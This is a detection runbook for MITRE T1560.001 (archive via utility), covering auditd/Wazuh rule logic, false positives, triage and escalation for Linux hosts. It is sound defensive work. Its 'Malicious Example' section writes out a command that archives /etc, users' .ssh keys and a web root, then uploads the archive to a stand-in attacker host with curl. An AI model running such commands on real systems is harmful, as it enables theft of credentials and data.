# RUNBOOK: T1560.001 — Archive via Utility

**Rule IDs:** 101038 (base) / 101039 (alert)
**Level:** 6 (Medium-low) | **Tactic:** Collection
**Platform:** Linux | **Log Source:** auditd execve -> Wazuh (stock rule 80700)

**Confidence:** 🟡 Medium. Archiving is a common administrative action, so this rule is scoped to archive
utilities run by a **logged-in user** (`auid>=1000`) — system and backup daemons are filtered out at the
audit layer. It surfaces the "stage data into an archive before exfil" step of an intrusion; on its own it
is a lead for triage, not a confirmed incident. Confidence rises sharply when it is followed by an
exfiltration alert (T1048) from the same host/user. **Validated live 2026-12-18** (captured alert in
`validation/alert_sample.json`).

---

## Alert Summary
A logged-in user ran an archive utility (tar, zip, gzip, 7z, 7za, zstd). Adversaries compress collected
files into a single archive to stage them for exfiltration. Benign on its own, but a strong signal when it
precedes an outbound transfer or targets sensitive directories.

## What Triggered It
auditd logged an `execve` of an archive binary tagged with key `tripwire_archive`, and the actor's `auid`
is a real logged-in user (>= 1000). Stock Wazuh rule 80700 decodes the auditd event; 101038 matches the
key; 101039 escalates to an alert.

## Detection Architecture Notes
- The audit watch (see `auditd/audit.rules`) ties `execve` of each archive binary to the
  `tripwire_archive` key, with `-F auid>=1000 -F auid!=-1` so backup jobs, package builds and other system
  activity (auid = unset/`4294967295`) do not alert.
- The execve arguments **are** decoded into `audit.execve.a0..aN` (confirmed live:
  `a0=tar a1=czf a2=/tmp/loot.tgz a3=/etc/passwd a4=/etc/hosts`), so triage can read the full command — and
  the staging output path — straight from the alert. 101039 keys on the binary + actor to stay broad; a
  path-based escalation (e.g. archive of `/etc`, `/home`, `.ssh`, or output to `/tmp` / `/dev/shm`) using
  those `audit.execve` fields is a roadmap item.
- `tar` compresses by invoking `gzip`/`xz` as a child process, so a single `tar czf` produces **two**
  alerts (one for `tar`, one for `gzip`). This is expected; in triage treat them as one event (same
  `session`/`ppid`).
- Matching the binary by `-F exe=` means a renamed/copied archive tool is not caught by that watch; the
  command-line rules of neighbouring techniques and a generic execve baseline would be needed for that.

## False Positive Scenarios
- A developer or admin creating a release tarball, backup, or log bundle (`tar czf`), or compressing a file
  with gzip/zstd. Expected — review the source paths and the output location.
- `tar` invoked by a user-run build or deploy script.
- Restores (`tar xzf`) also match the binary; the command (extract vs create) distinguishes them in triage.

## Triage Steps
1. Read `audit.command` (the binary) and `audit.auid` (which user) from the alert.
2. Pull the full command from the raw auditd event (proctitle) or shell history: what was archived, and
   where was the archive written? An archive of `/etc`, `/home`, `/var/www`, SSH keys, or a database dump
   is high priority.
3. Where did the output go? An archive written to `/tmp`, `/dev/shm`, or a web-served directory is a
   staging indicator.
4. Correlate with nearby alerts on the same host/user: a preceding discovery burst, or a following outbound
   transfer (curl/scp/nc — T1048). Archive-then-exfil is the pattern that confirms collection.
5. Check whether the user and the action are expected for this host's role.

## Malicious Example
Staging sensitive files for theft, then exfiltrating:

    tar czf /tmp/loot.tgz /etc /home/*/.ssh /var/www   (archive — 101039)
    curl -T /tmp/loot.tgz https://attacker.example/up   (exfil — see T1048)

## Escalation Criteria
Escalate immediately if:
- The archive targets credential stores, config, web roots, or databases.
- The output is written to a staging/world-writable path and/or followed by an outbound transfer.
- The actor or the host has no business creating archives of that data.
